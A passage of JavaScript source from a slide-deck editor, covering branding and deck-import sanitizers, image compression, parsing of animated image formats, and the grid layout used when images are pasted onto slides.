      if (Array.isArray(it.slides)) it.slides = it.slides.map(sanitizeSlide).filter(Boolean);
      return it;
    }) : lane.items;
    return { ...withoutReservedKeys(lane), items };
  });
}

// Branding number: a finite number clamped to [min, max]; all other types and
// NaN / Infinity give the default. Both bounds are needed: a negative or huge
// size goes to layout arithmetic and inline CSS. A value <= 0 on a field with a
// positive minimum is "not set" (the renderers read these as `value || default`),
// so it gives the default, not the minimum.
function clampBrandingNumber(v, min, max, dflt) {
  if (typeof v !== "number" || !Number.isFinite(v) || (v <= 0 && min > 0)) return dflt;
  return Math.max(min, Math.min(v, max));
}
// The bounds contain each value that the branding panel controls can produce.
const BRANDING_NUMERIC_BOUNDS = {
  accentHeight: [0, 20], logoSize: [20, 120], footerSize: [6, 16],
  imgMaxWidth: [300, 960], imgQuality: [0.15, 0.85],
};
// Footer text. Import keeps its limit; the reload and reducer doors had no
// limit before v13.96 and get a generous one (BRANDING_TEXT_MAX).
const BRANDING_TEXT_LIMITS = { footerLeft: 100, footerCenter: 100, footerRight: 100 };
const BRANDING_TEXT_MAX = 2000;
const BRANDING_COLOR_KEYS = new Set(["accentColor", "footerBg", "footerColor"]);
const BRANDING_LOGO_POSITIONS = new Set(["top-left", "top-right", "bottom-left", "bottom-right"]);

// ONE branding sanitizer for the three doors into `branding`: deck import
// (fill = true: a full object; each missing or invalid field gets its default),
// storage reload and the SET_BRANDING reducer (fill = false: only the keys that
// the input carries, in the input order). Same field rules on each door:
//   - only the keys of defaultBranding are kept (allowlist);
//   - toggles -> boolean; numbers -> clampBrandingNumber; logoPosition -> enum;
//   - colors -> cssColor (the gate of the render sink). A color is never cut:
//     a cut value is a different, invalid color. A rejected color gets the
//     default on import and is dropped on the other doors;
//   - footer text -> import: sanitizeString (as before). Reload and reducer:
//     string type, NUL strip and length limit only. The text that the user
//     types in the branding panel must stay as typed ("a < b", "<Team>"); the
//     sink is a React text node and the exporters encode;
//   - logo -> inline data:image/* only (an <img src> fetch sink).
// A persisted or dispatched branding object is never more trusted than a deck.
function sanitizeBranding(raw, fill) {
  const r = isPlainDeckObject(raw) ? raw : {};
  const b = {};
  for (const k of Object.keys(fill ? defaultBranding : r)) {
    if (!Object.prototype.hasOwnProperty.call(defaultBranding, k)) continue;
    const v = Object.prototype.hasOwnProperty.call(r, k) ? r[k] : undefined;
    const d = defaultBranding[k];
    if (k === "enabled") b[k] = !!v;
    else if (k === "accentBar") b[k] = v !== false;
    else if (k in BRANDING_NUMERIC_BOUNDS) b[k] = clampBrandingNumber(v, ...BRANDING_NUMERIC_BOUNDS[k], d);
    else if (k === "logoPosition") b[k] = BRANDING_LOGO_POSITIONS.has(v) ? v : d;
    else if (k === "logo") {
      const logo = sanitizeImageDataUri(typeof v === "string" ? sanitizeUrl(v, ["data:"]) : "");
      if (logo) b.logo = logo; else if (fill) b.logo = null;
    }
    // Import keeps its rule "an empty text field gets the default"; on the
    // other doors an empty string is a user edit (a cleared footer) and stays.
    else if (BRANDING_COLOR_KEYS.has(k)) {
      const c = cssColor(v);
      if (c) b[k] = c; else if (fill) b[k] = d;
    }
    else if (typeof v !== "string") b[k] = d;
    else if (fill) b[k] = v ? sanitizeString(v, BRANDING_TEXT_LIMITS[k]) : d;
    else b[k] = v.replace(/\u0000/g, "").slice(0, BRANDING_TEXT_MAX);
  }
  scrubColorFields(b);
  return b;
}

// SECURITY (storage-load re-sanitization, branding leg): resanitizeLoadedLanes
// above re-scrubs slide/block content read back from storage but leaves
// `branding` untouched (it isn't "slide content"). Branding feeds raw-CSS
// sinks, an <img src> and renderer string methods, so a value that predates a
// sanitizer fix (or reached storage through an ingestion gap) would reload with
// its dangerous value intact. This runs the SAME sanitizeBranding as the import
// and SET_BRANDING doors. null / undefined stay (the caller uses its default);
// all other values that are not a plain object give the default branding.
// (v13.27; shared sanitizer v13.96)
function resanitizeLoadedBranding(branding) {
  if (branding == null) return branding;
  return isPlainDeckObject(branding) ? sanitizeBranding(branding, false) : { ...defaultBranding };
}

// Lane/module ids a deck may keep when the caller passes { keepIds: true }.
// Type-checked first (no coercion), charset-limited, no leading "_" (reserved
// for renderer-private keys). Anything else is replaced by a fresh uid().
const KEEPABLE_DECK_ID = /^[A-Za-z0-9][A-Za-z0-9-]{0,63}$/;
// Ids key plain-object maps (gallery counts/colours, per-module storage
// chunks). An id that names an Object.prototype member would read the
// inherited value (a function) instead of "missing", so it is not keepable.
const isKeepableDeckId = (v) => typeof v === "string" && KEEPABLE_DECK_ID.test(v) && !(v in Object.prototype);

// Live deck update (external edit / deck switch): `sanitized` came from
// validateAndSanitizeDeck(raw, { keepIds: true }). A lane/module whose id was
// freshly minted (the raw id was missing/invalid/duplicate) takes the id at the
// same position in `cur`, so selection survives an editor that dropped ids —
// but only when that id is valid and not already used in `sanitized` (ids stay
// unique). Ids the file kept are never overwritten (CR01).
function adoptPriorDeckIds(sanitized, raw, cur) {
  if (!sanitized || !Array.isArray(sanitized.lanes) || !cur || !Array.isArray(cur.lanes)) return sanitized;
  const rawIds = new Set();
  for (const l of (raw && Array.isArray(raw.lanes) ? raw.lanes : [])) {
    if (l && typeof l.id === "string") rawIds.add(l.id);
    for (const it of (l && Array.isArray(l.items) ? l.items : [])) if (it && typeof it.id === "string") rawIds.add(it.id);
  }
  const used = new Set();
  for (const l of sanitized.lanes) { used.add(l.id); for (const it of l.items || []) used.add(it.id); }
  const adopt = (obj, prior) => {
    if (rawIds.has(obj.id) || !prior || !isKeepableDeckId(prior.id) || used.has(prior.id)) return;
    used.delete(obj.id); obj.id = prior.id; used.add(obj.id);
  };
  sanitized.lanes.forEach((l, li) => {
    const cl = cur.lanes[li];
    adopt(l, cl);
    (l.items || []).forEach((it, ii) => adopt(it, cl && Array.isArray(cl.items) ? cl.items[ii] : null));
  });
  return sanitized;
}

// The deck content the local/desktop shell writes to the file (part-app.jsx
// flushLocalStateRef). Its JSON is the no-edit guard's signature: a flush whose
// signature equals the file's known content is skipped, so opening a deck the
// user did not change never writes the file (CR01).
function localDeckPayload(s) {
  // `session` only when set: a deck without one writes byte-identical JSON, so the
  // no-edit guard and existing files stay unchanged.
  return { deckTitle: s.deckTitle, lanes: s.lanes, branding: s.branding, guidelines: s.guidelines, ...(s.session ? { session: s.session } : {}), ...(s.theme ? { theme: s.theme } : {}) };
}

function validateAndSanitizeDeck(raw, opts) {
  if (!raw || typeof raw !== "object") throw new Error("Invalid deck format");
  if (!Array.isArray(raw.lanes)) throw new Error("Missing lanes array");
  // Default (fresh import): every lane/module id is re-minted so an imported
  // deck can never collide with ids already in state. keepIds (full-deck
  // replace, e.g. the startup patch): keep each valid id that is unique across
  // ALL lanes + modules of this deck; a duplicate or invalid id is repaired
  // with a fresh one, so the collision defense still holds inside the deck.
  const keepIds = !!(opts && opts.keepIds === true);
  const seenIds = new Set();
  const deckId = (v) => {
    if (keepIds && isKeepableDeckId(v) && !seenIds.has(v)) { seenIds.add(v); return v; }
    let id = uid();
    while (seenIds.has(id)) id = uid();
    seenIds.add(id);
    return id;
  };
  // Clamp rather than throw: a >50-lane deck must not be able to trip an exception
  // that a fail-open caller would catch and then load raw, unsanitized (sanitizer off-switch).
  const lanes = raw.lanes.slice(0, 50).map((lane) => {
    if (!lane || typeof lane !== "object") return null;
    const laneId = deckId(lane.id);
    const items = Array.isArray(lane.items) ? lane.items.slice(0, 200).map((item) => {
      const clean = sanitizeItem(item);
      if (clean) clean.id = deckId(item.id);
      return clean;
    }).filter(Boolean) : [];
    return { id: laneId, title: sanitizeString(lane.title || "Untitled", 100), collapsed: !!lane.collapsed, items };
  }).filter(Boolean);
  // Branding: the shared sanitizer (type, range, enum, text, color scrub, logo
  // as an inline data: image). Unknown keys are dropped.
  const importedBranding = sanitizeBranding(raw.branding, true);
  // guidelines is deck-supplied text injected into the Vera system prompt. Strip
  // control chars (defense-in-depth: no smuggled NUL/bidi/format scaffolding) and
  // cap length. NOTE: this is not a complete prompt-injection defense — the field
  // is by design honored by the model; treat third-party decks accordingly.
  const importedGuidelines = typeof raw.guidelines === "string"
    ? raw.guidelines.replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u206f\ufeff]/g, "").slice(0, 2000)
    : "";
  return { lanes, guidelines: importedGuidelines, selectedId: null, slideIndex: 0, fullscreen: VELA_PRESENTATION_MODE, chatOpen: false,
    chatMessages: [{ role: "assistant", content: "Deck imported successfully! Ready to sail. ⛵🖖", ts: now() }],
    chatLoading: false, lastDebug: "", branding: importedBranding,
    // Key ALWAYS present (value or null): LOAD spreads the payload over state,
    // so a missing key would keep the previous deck's session.
    session: sanitizeSession(raw.session),
    // Same rule for the deck theme (null when the deck has none or it is invalid).
    theme: sanitizeTheme(raw.theme) };
}

// ━━━ Image Compression ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const PNG_KEEP_MAX = 400000; // max data-URL length of a kept (transparent) PNG
// `opts.strict` (drop + paste): resolve null — never the original — when the
// image cannot be decoded or exceeds IMAGE_MAX_PIXELS, so an undecodable or
// decompression-bomb file is rejected instead of stored raw. Without it the
// behaviour is unchanged (chat keeps the fail-open default).
// `opts.keepAnimation` (drop + paste): an animated GIF / WebP / APNG is kept as
// its original bytes (a canvas re-encode keeps only the first frame), when it
// passes animatedImageKeep (`opts.onKeep()` is then called). Otherwise it is
// re-encoded as a still image and `opts.onStill()` is called, so the caller can
// tell the user. A kept APNG labelled image/apng is stored as image/png (same
// bytes): the deck raster allowlist names png only.
function compressImage(dataUrl, maxWidth = 800, quality = 0.7, opts) {
  const strict = !!(opts && opts.strict);
  const anim = opts && opts.keepAnimation ? animatedImageInfo(dataUrl) : null;
  return new Promise((resolve) => {
    const img = new Image();
    img.onload = () => {
      if (strict && !((img.naturalWidth || 0) * (img.naturalHeight || 0) <= IMAGE_MAX_PIXELS)) { resolve(null); return; }
      if (anim) {
        // The browser decoded it (onload) and it is under the pixel cap: keep the
        // original bytes. No resize: the slide scales it with CSS.
        if (anim.url && animatedImageKeep(anim.url, anim, img.naturalWidth || 0, img.naturalHeight || 0)) {
          if (typeof opts.onKeep === "function") opts.onKeep();
          resolve(anim.url); return;
        }
        if (typeof opts.onStill === "function") opts.onStill();
      }
      let w = img.width, h = img.height;
      if (w > maxWidth) { h = Math.round(h * maxWidth / w); w = maxWidth; }
      const c = document.createElement("canvas");
      c.width = w; c.height = h;
      const ctx = c.getContext("2d");
      ctx.drawImage(img, 0, 0, w, h);
      // HI7: JPEG has no alpha. An image with transparent pixels (PNG, GIF,
      // WebP, SVG...) keeps them as PNG, but only while the PNG stays small
      // (PNG_KEEP_MAX chars), so a paste cannot grow the deck without bound.
      // Otherwise (or for an image too large to scan) it is JPEG on white, not on
      // the canvas's transparent black.
      let alpha = false;
      if (!/^data:image\/jpe?g[;,]/i.test(dataUrl) && w * h <= 4e6) {
        try { const px = ctx.getImageData(0, 0, w, h).data; for (let k = 3; k < px.length; k += 4) if (px[k] < 255) { alpha = true; break; } } catch (_) { alpha = false; }
      }
      if (alpha) {
        const png = c.toDataURL("image/png");
        if (png.length <= PNG_KEEP_MAX) { resolve(png); return; }
      }
      ctx.globalCompositeOperation = "destination-over";
      ctx.fillStyle = "#ffffff";
      ctx.fillRect(0, 0, w, h);
      resolve(c.toDataURL("image/jpeg", quality));
    };
    img.onerror = () => resolve(strict ? null : dataUrl);
    img.src = dataUrl;
  });
}

// ━━━ Animated images (GIF / WebP / APNG) ━━━
// Max data-URL length of a kept animated image (~2.2 MB of file). The bytes are
// stored in the deck as they are, so this bounds how much one paste can grow it.
const ANIMATED_KEEP_MAX = 3000000;
// Max frame count of a kept animated image (bounds decode work per loop).
const ANIMATED_MAX_FRAMES = 1000;
// Max frame size and total pixels (size x frames) of a kept animated image. The
// browser can hold a decoded RGBA buffer per frame; a still image is scaled down,
// a kept animation is not, so a small file with a huge canvas is stored still.
const ANIMATED_MAX_FRAME_PIXELS = 4e6;
const ANIMATED_MAX_TOTAL_PIXELS = 400e6;
// Base64 chars the walk reads from a data URL over ANIMATED_KEEP_MAX (multiple of
// 4). Such an image is never kept; the walk only finds out whether it is animated
// (for the "added as still" notice) without decoding the whole file.
const ANIMATED_PREFIX_CHARS = 1000000;
// Deck save size cap per host. Kept animations are not compressed, so without a
// deck budget a few of them pass the host's cap and every later save fails.
// - serve.py (local preview) and the desktop app: 20 MiB. serve.py refuses a
//   larger body (SAVE_MAX_BYTES, parity-tested); the desktop reads up to 50 MiB.
// - Claude.ai artifact: the whole deck is ONE window.storage key (MASTER_KEY).
//   Its cap is a platform limit we cannot read or raise; 5 MB is the documented
//   value, not measured. It is also the default for any host we cannot identify.
const VELA_DECK_SAVE_MAX_BYTES = 20 * 1024 * 1024;
const VELA_ARTIFACT_SAVE_MAX_BYTES = 5000000;
const velaDeckSaveLimit = () => {
  const desktop = velaHostValue("__velaAgentReady", "boolean") !== undefined || !!velaHostValue("__velaAgentInfo", "object");
  return (VELA_LOCAL_MODE || desktop) ? VELA_DECK_SAVE_MAX_BYTES : VELA_ARTIFACT_SAVE_MAX_BYTES;
};
// Embedded images may fill at most 75% of the cap when a kept animation is
// added; the rest is room for slide text, other fields and the JSON around them.
// Past the budget a new animation is stored as a still image instead.
const animatedDeckBudget = (limit = velaDeckSaveLimit()) => Math.floor(limit * 0.75);
// Read-only structure walk of the image bytes. Returns { mime, frames, url } for
// an animated image (2+ frames; frames stops counting at ANIMATED_MAX_FRAMES + 1;
// url = canonical data URL, absent when the input is over ANIMATED_KEEP_MAX),
// or null (still, unknown, malformed, too large to read).
// It never decodes pixels and never trusts the declared MIME type: the format
// comes from the magic bytes and must equal the data URL's type (fail closed).
// Every read is bounds-checked; the walk stops at the first malformed or
// truncated structure and counts only the frames read before it.
function animatedImageInfo(dataUrl) {
  if (typeof dataUrl !== "string") return null;
  const m = /^data:image\/(gif|webp|png|apng);base64,/i.exec(dataUrl);
  if (!m) return null;
  const payload = dataUrl.length > ANIMATED_KEEP_MAX
    ? dataUrl.slice(m[0].length, m[0].length + ANIMATED_PREFIX_CHARS)
    : dataUrl.slice(m[0].length);
  if (!/^[A-Za-z0-9+/]+={0,2}$/.test(payload)) return null;
  let bin;
  try { bin = atob(payload); } catch (_) { return null; }
  const n = bin.length, u8 = (i) => bin.charCodeAt(i) & 255;
  const tag = (i) => bin.slice(i, i + 4);
  const type = m[1].toLowerCase() === "apng" ? "png" : m[1].toLowerCase();
  let frames = 0;
  if (type === "gif") {
    if (!/^GIF8[79]a/.test(bin.slice(0, 6)) || n < 13) return null;
    let p = 13;
    if (u8(10) & 0x80) p += 3 * (1 << ((u8(10) & 7) + 1));
    const skipSub = () => { while (p < n) { const s = u8(p); p += 1 + s; if (s === 0) return true; } return false; };
    for (;;) {
      if (p >= n) break; // no trailer: browsers still play the frames read so far
      const b = u8(p);
      if (b === 0x3B) break;
      if (b === 0x21) { p += 2; if (!skipSub()) break; continue; }
      if (b !== 0x2C || p + 10 > n) break;
      const f = u8(p + 9);
      p += 10;
      if (f & 0x80) p += 3 * (1 << ((f & 7) + 1));
      p += 1; // LZW minimum code size
      if (!skipSub()) break;
      if (++frames > ANIMATED_MAX_FRAMES) break;
    }
  } else if (type === "webp") {
    if (n < 12 || tag(0) !== "RIFF" || tag(8) !== "WEBP") return null;
    let p = 12, anim = false;
    while (p + 8 <= n) {
      const t = tag(p), len = (u8(p + 4) | (u8(p + 5) << 8) | (u8(p + 6) << 16) | (u8(p + 7) << 24)) >>> 0;
      if (t === "ANIM") anim = true;
      else if (t === "ANMF" && ++frames > ANIMATED_MAX_FRAMES) break;
      p += 8 + len + (len & 1);
    }
    if (!anim) return null;
  } else {
    if (bin.slice(0, 8) !== "\x89PNG\r\n\x1a\n") return null;
    // acTL must come before the first IDAT. A frame is counted only when its
    // fcTL is followed by image data (IDAT, or fdAT), as a decoder counts it;
    // the count is never more than acTL declares.
    let p = 8, declared = -1, seenIdat = false, open = false, real = 0;
    while (p + 12 <= n) {
      const len = ((u8(p) << 24) | (u8(p + 1) << 16) | (u8(p + 2) << 8) | u8(p + 3)) >>> 0, t = tag(p + 4);
      if (t === "IEND") break;
      if (t === "IDAT" || t === "fdAT") {
        if (t === "IDAT") seenIdat = true;
        if (open) { open = false; if (++real > ANIMATED_MAX_FRAMES) break; }
      } else if (t === "acTL" && !seenIdat && declared < 0) {
        if (len < 8 || p + 16 > n) return null;
        declared = ((u8(p + 8) << 24) | (u8(p + 9) << 16) | (u8(p + 10) << 8) | u8(p + 11)) >>> 0;
      } else if (t === "fcTL" && declared >= 0) open = true;
      p += 12 + len;
    }
    frames = declared < 0 ? 0 : Math.min(declared, real);
  }
  if (frames < 2) return null;
  const out = { mime: "image/" + type, frames };
  if (dataUrl.length <= ANIMATED_KEEP_MAX) out.url = "data:" + out.mime + ";base64," + payload;
  return out;
}
// Keep the original bytes only when the size, frame and pixel caps hold and
// they also pass the deck's own raster check
// (the same allowlist the reducer applies), so the kept value is never changed
// or dropped later.
function animatedImageKeep(dataUrl, anim, w, h) {
  const px = (w > 0 && h > 0) ? w * h : Infinity;
  return !!anim && anim.frames >= 2 && anim.frames <= ANIMATED_MAX_FRAMES
    && px <= ANIMATED_MAX_FRAME_PIXELS && px * anim.frames <= ANIMATED_MAX_TOTAL_PIXELS
    && typeof dataUrl === "string" && dataUrl.length <= ANIMATED_KEEP_MAX
    && sanitizeImageDataUri(dataUrl) === dataUrl;
}
// Total length of the data-URL image strings in a deck value (lanes or a slide).
// A plain bounded walk: depth-capped, and it only reads strings. Used for the
// animatedDeckBudget check before a kept animation is added.
// The cap clears the deepest sanitized deck: lanes → item → slide → block is 8
// hops, then up to MAX_SUBOBJECT_DEPTH (32) hops of nested grids (MAX_BLOCK_DEPTH
// block levels); 64 adds headroom and still bounds the recursion.
function deckEmbeddedImageChars(v, depth = 0) {
  if (typeof v === "string") return /^data:image\//i.test(v) ? v.length : 0;
  if (!v || typeof v !== "object" || depth > 64) return 0;
  let t = 0;
  for (const k in v) if (Object.prototype.hasOwnProperty.call(v, k)) t += deckEmbeddedImageChars(v[k], depth + 1);
  return t;
}
// True when a kept animation of `len` chars still fits the deck budget.
const animatedFitsDeck = (lanes, len, budget = animatedDeckBudget()) => deckEmbeddedImageChars(lanes) + len <= budget;

// ━━━ Image settings & paste helpers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
let IMG_SETTINGS = { maxWidth: defaultBranding.imgMaxWidth, quality: defaultBranding.imgQuality };
const compressSlideImage = (dataUrl) => compressImage(dataUrl, IMG_SETTINGS.maxWidth, IMG_SETTINGS.quality);

// Natural aspect ratio (width / height) of a data URL image. Resolves 1 on error
// so callers can treat undecodable images as square. Used by paste heuristics to
// decide stacked-vs-side-by-side layout (wide images read better stacked below).
const imageAspect = (dataUrl) => new Promise((resolve) => {
  const img = new Image();
  img.onload = () => resolve(img.height ? img.width / img.height : 1);
  img.onerror = () => resolve(1);
  img.src = dataUrl;
});
// Natural size {w, h} of a data URL image; {w: 0, h: 0} on error (CR23 paste caps).
const imageNaturalSize = (dataUrl) => new Promise((resolve) => {
  const img = new Image();
  img.onload = () => resolve({ w: img.naturalWidth || 0, h: img.naturalHeight || 0 });
  img.onerror = () => resolve({ w: 0, h: 0 });
  img.src = dataUrl;
});

// Decide the layout for a slide an image is being pasted onto. Returns the layout
// the slide should carry: an explicit author layout is preserved; an empty/mostly-
// title slide or a wide landscape image (aspect >= 1.6, e.g. screenshots) stacks
// the image below ("stack"); otherwise the slide is promoted to "image-right" so
// the image sits beside the existing body content. aspect = image width / height.
const PASTE_TITLE_BLOCKS = new Set(["heading", "text", "subtitle", "badge", "quote"]);
function pasteImageLayout(slide, aspect, n, aspects, measure, naturalW) {
  const layout = slide && slide.layout;
  if (layout && layout !== "stack") return layout; // respect explicit author layout
  const body = ((slide && slide.blocks) || []).filter((b) => b.type !== "image" && b.type !== "spacer" && b.type !== "divider");
  const mostlyTitle = body.length <= 2 && body.every((b) => PASTE_TITLE_BLOCKS.has(b.type));
  const hasContent = body.length > 0 && !mostlyTitle;
  // Heavy body text + a grid of images (>=3): don't cram the grid into a half.
  // Keep the slide stacked so the text reads as a full-width header and the
  // image run grids full-width below it (the renderer auto-grids the run).
  const wide = aspect >= 1.6;
  const rule = (hasContent && n >= 3) ? "stack" : (!mostlyTitle && !wide) ? "image-right" : "stack";
  // CR23: with every image aspect known, compare the two candidates and keep the
  // one that shows the most image area (see pasteLayoutArea). The count rule
  // above is the fallback when the estimate cannot be made.
  if (!body.length || !Array.isArray(aspects) || aspects.length !== n) return rule;
  const split = pasteLayoutArea(slide, aspects, "image-right", measure, naturalW), stack = pasteLayoutArea(slide, aspects, "stack", measure, naturalW);
  if (split == null || stack == null) return rule;
  return split > stack ? "image-right" : "stack";
}

// Split-column flex the paste handler gives a split slide it lays out itself: a
// lone square/portrait image gives the text the larger share; a grid splits 1:1.
function pasteSplitFlex(n, aspect) {
  return n === 1 && aspect <= 1.2 ? [1.4, 1] : [1, 1];
}

// CR23: estimated image area (slide px^2) for `aspects` on `slide` in layout
// "stack" (body text on top, image grid full width below) or "image-right" (body
// text beside an image column), at the default 960x540 geometry. The image area
// comes from imageGridPlan(), the same packing the renderer draws, so the two
// cannot disagree. The body height comes from `measure(width)` (the paste handler
// measures the rendered blocks); without it, from a per-block estimate that
// covers every block type. A stacked slide whose text overflows is scaled down as
// a whole (area x scale^2). A split slide widens its columns when it scales, so
// its image column keeps its visual size. Null only for a custom slide padding.
const PASTE_TEXT_METRICS = { heading: ["2xl", 1.2, 0.56], text: ["md", 1.6, 0.5], bullets: ["md", 1.6, 0.5], quote: ["xl", 1.4, 0.52] };
function pasteBodyEstimate(body, w, gap) {
  let total = 0;
  for (const b of body) {
    const m = PASTE_TEXT_METRICS[b.type];
    if (b.type === "badge") total += 28;
    else if (m) {
      const px = parseFloat(BASE_SIZES[b.size] || BASE_SIZES[m[0]]) * 16, lineH = px * m[1];
      const lines = (str, width) => String(str == null ? "" : str).split("\n").reduce((k, seg) => k + Math.max(1, Math.ceil(seg.length * px * m[2] / Math.max(40, width))), 0);
      if (b.type === "bullets") {
        const items = Array.isArray(b.items) ? b.items : [];
        total += items.reduce((h, it) => h + lines(typeof it === "string" ? it : it && it.text, w - 28) * lineH, 0) + Math.max(0, items.length - 1) * (Number(b.gap) || 8);
      } else total += lines(b.text, b.type === "quote" ? w * 0.85 : w) * lineH;
    }
    // Conservative, width-free estimates for every other block type.
    else if (Array.isArray(b.rows)) total += 44 + b.rows.length * 38;
    else if (b.type === "code") total += 36 + String(b.text || "").split("\n").length * 20;
    else if (b.type === "chart") total += 240;
    else if (Array.isArray(b.items)) total += 24 + b.items.length * 44;
    else total += 90;
    total += gap;
  }
  return Math.max(0, total - gap);
}
function pasteLayoutArea(slide, aspects, layout, measure, naturalW) {
  if (!slide || slide.padding != null || !Array.isArray(aspects) || !aspects.length) return null;
  if (!aspects.every((a) => typeof a === "number" && a > 0 && Number.isFinite(a))) return null;
  const body = (slide.blocks || []).filter((b) => b && b.type !== "image" && b.type !== "spacer" && b.type !== "divider");
  const gap = Number(slide.gap) || 12, W = 864, H = 468;
  const textH = (w) => {
    const m = typeof measure === "function" ? measure(w) : null;
    return typeof m === "number" && Number.isFinite(m) && m >= 0 ? m : pasteBodyEstimate(body, w, gap);
  };
  const n = aspects.length;
  // Upscale caps (natural widths, optional): a grid cell draws an image at most
  // GRID_IMG_MAX_UPSCALE x natural size; a lone side image at most 1x.
  const known = Array.isArray(naturalW) && naturalW.length === n;
  const capGrid = known ? naturalW.map((w) => w * GRID_IMG_MAX_UPSCALE) : undefined;
  // The author's imageCols pins the grid, clamped as renderImageGrid does, so the
  // estimate packs the images as the slide renders them. A lone side image does
  // not render as a grid, so the pin does not apply to it.
  const pinned = slide.imageCols ? Math.min(6, Math.max(1, slide.imageCols | 0)) : 0;
  if (layout === "stack") {
    const head = body.length ? textH(W) + gap : 0;
    // The renderer's one-row floor (renderImageGrid minGridH).
    const gridH = Math.max(H - head, 72);
    const s = Math.min(1, H / (head + gridH));
    return imageGridPlan(aspects, W, gridH, gap, gridColsFor(n, "full"), pinned, capGrid).area * s * s;
  }
  const [cf, imf] = pasteSplitFlex(n, aspects[n - 1]);
  const colW = (W - (Number(slide.splitGap) || 32)) / (cf + imf);
  return imageGridPlan(aspects, colW * imf, H, gap, gridColsFor(n, "half"), n === 1 ? 0 : pinned, n === 1 && known ? naturalW : capGrid).area;
}

// CR23: body-height probe for pasteLayoutArea(). When a paste starts, it copies
// (cloneNode) the rendered non-image blocks of the on-screen slide. measure(w)
// lays the copies out at width w in a hidden box inside the slide and returns
// their stacked height in slide px, so every block type (table, chart, code...)
// is measured, not guessed. Null when the viewport does not show `slide`.
function pasteBodyProbe(root, slide) {
  const vp = root && root.querySelector ? root.querySelector("[data-testid='slide-viewport']") : null;
  if (!vp || !slide) return null;
  const els = Array.from(vp.querySelectorAll("[data-block-type]")).filter((el) => el.getAttribute("data-block-type") !== "image" && !el.parentElement.closest("[data-block-type]"));
  if (els.length !== (slide.blocks || []).filter((b) => b && b.type !== "image").length) return null;
  if (!els.length) return () => 0;
  const host = els[0].parentElement, copies = els.map((el) => el.cloneNode(true));
  const gap = Number(slide.gap) || 12, cache = new Map();
  return (w) => {
    if (cache.has(w)) return cache.get(w);
    let h = null;
    if (host && host.isConnected) {
      const probe = document.createElement("div");
      probe.setAttribute("aria-hidden", "true");
      probe.style.cssText = `position:absolute;left:0;top:0;visibility:hidden;pointer-events:none;display:flex;flex-direction:column;gap:${gap}px;width:${Math.max(1, Math.round(w))}px`;
      copies.forEach((c) => probe.appendChild(c));
      host.appendChild(probe);
      h = probe.offsetHeight;
      probe.remove();
    }
    cache.set(w, h);
    return h;
  };
}

// Columns for a run of `n` images, by region. "full" = image-only slide or a
// full-width run below text; "half" = the image column beside body content.
// Count-driven so the arrangement is a pure function of the run length (paste,
// AI, or import all self-heal, and removal re-grids for free — no stored geometry).
//   full:  1→1 solo · 2→1x2 · 3→1x3 · 4→2x2 · 5→3+2 (last row centered)
//   half:  1→1 · >=2→2 (2-up, incomplete last row centered)
function gridColsFor(n, region) {
  n = Math.max(1, n | 0);
  if (region === "half") return n <= 1 ? 1 : 2;
  return ({ 1: 1, 2: 2, 3: 3, 4: 2, 5: 3 })[n] || 3;
}

// CR23: the image-grid packing. The renderer (renderImageGrid) and the paste
// layout chooser (pasteLayoutArea) both use it, so they cannot disagree.
// A plan is a list of rows; each row is { cells: [{ i, f }], gc, hw }:
//   cell width = (boxW - gap * gc) * f     (f = share of the row width)
//   row height = (boxH - gap * (rows - 1)) * hw / sum(hw)
// Each image is drawn with objectFit:contain in its cell. Candidates:
//   - uniform grids of 1..6 columns (equal cells; a short last row is centered);
//   - for mixed aspect ratios, "justified" rows: consecutive images share one
//     row height and get widths in proportion to their aspect (every row split).
// The count-driven uniform grid (`fallback` columns) wins unless another plan
// shows at least 5% more image area, so the arrangement is stable. `pinned`
// (the author's imageCols) forces a uniform grid. Unknown aspects or box → the
// fallback grid with area 0. aspects = width / height of each image, in order;
// maxW (optional) = the widest each image may be drawn (the upscale cap).
// lead (optional, the narrow portrait canvas): a portrait first image keeps the
// lead position (a row of its own) when that plan has at least
// IMAGE_LEAD_AREA_SHARE of the best plan's area. A portrait image is the one
// that the area rule moves out of the first row, and it is the author's opener.
const IMAGE_LEAD_AREA_SHARE = 0.85;
function imageGridPlan(aspects, boxW, boxH, gap, fallback, pinned, maxW, lead) {
  const n = Array.isArray(aspects) ? aspects.length : 0;
  const g = Math.max(0, Number(gap) || 0);
  const valid = n > 0 && boxW > 0 && boxH > 0 && aspects.every((a) => typeof a === "number" && a > 0 && Number.isFinite(a));
  const uniform = (c) => {
    const rows = [];
    for (let s = 0; s < n; s += c) rows.push({ cells: aspects.slice(s, s + c).map((_, k) => ({ i: s + k, f: 1 / c })), gc: c - 1, hw: 1 });
    return { rows, cols: c };
  };
  const areaOf = (rows) => {
    const avail = boxH - g * (rows.length - 1), sumHw = rows.reduce((t, r) => t + r.hw, 0);
    if (!(avail > 0 && sumHw > 0)) return 0;
    let area = 0;
    for (const r of rows) {
      const h = avail * r.hw / sumHw;
      for (const c of r.cells) {
        const w = (boxW - g * r.gc) * c.f, a = aspects[c.i];
        if (!(w > 0)) return 0;
        const cap = maxW && maxW[c.i] > 0 ? maxW[c.i] : Infinity;
        const iw = Math.min(w, h * a, cap);
        area += iw * iw / a;
      }
    }
    return area;
  };
  const pack = (p) => ({ ...p, area: valid ? areaOf(p.rows) : 0 });
  if (pinned) return pack(uniform(Math.min(6, Math.max(1, pinned | 0))));
  if (n <= 1) return pack(uniform(1));
  const base = pack(uniform(Math.min(n, Math.max(1, fallback | 0))));
  if (!valid) return base;
  // Drawn width of each image in its cell (objectFit:contain, no upscale cap).
  const fitW = (rows) => {
    const avail = boxH - g * (rows.length - 1), sumHw = rows.reduce((t, r) => t + r.hw, 0), out = [];
    for (const r of rows) for (const c of r.cells) out[c.i] = Math.max(0, Math.min((boxW - g * r.gc) * c.f, avail * r.hw / sumHw * aspects[c.i]));
    return out;
  };
  const baseW = fitW(base.rows);
  // Fairness for justified rows (a higher total area alone is not enough):
  // images of the same aspect are drawn at the same size, and no image is drawn
  // at less than half the area the count-driven uniform grid gives it. Without
  // this, a wide banner shares a row with a photo and shrinks that photo to a
  // sliver while an identical photo in the next row is drawn large.
  const fair = (rows) => {
    const w = fitW(rows);
    for (let i = 0; i < n; i++) {
      if (w[i] * w[i] < 0.5 * baseW[i] * baseW[i]) return false;
      for (let j = i + 1; j < n; j++) {
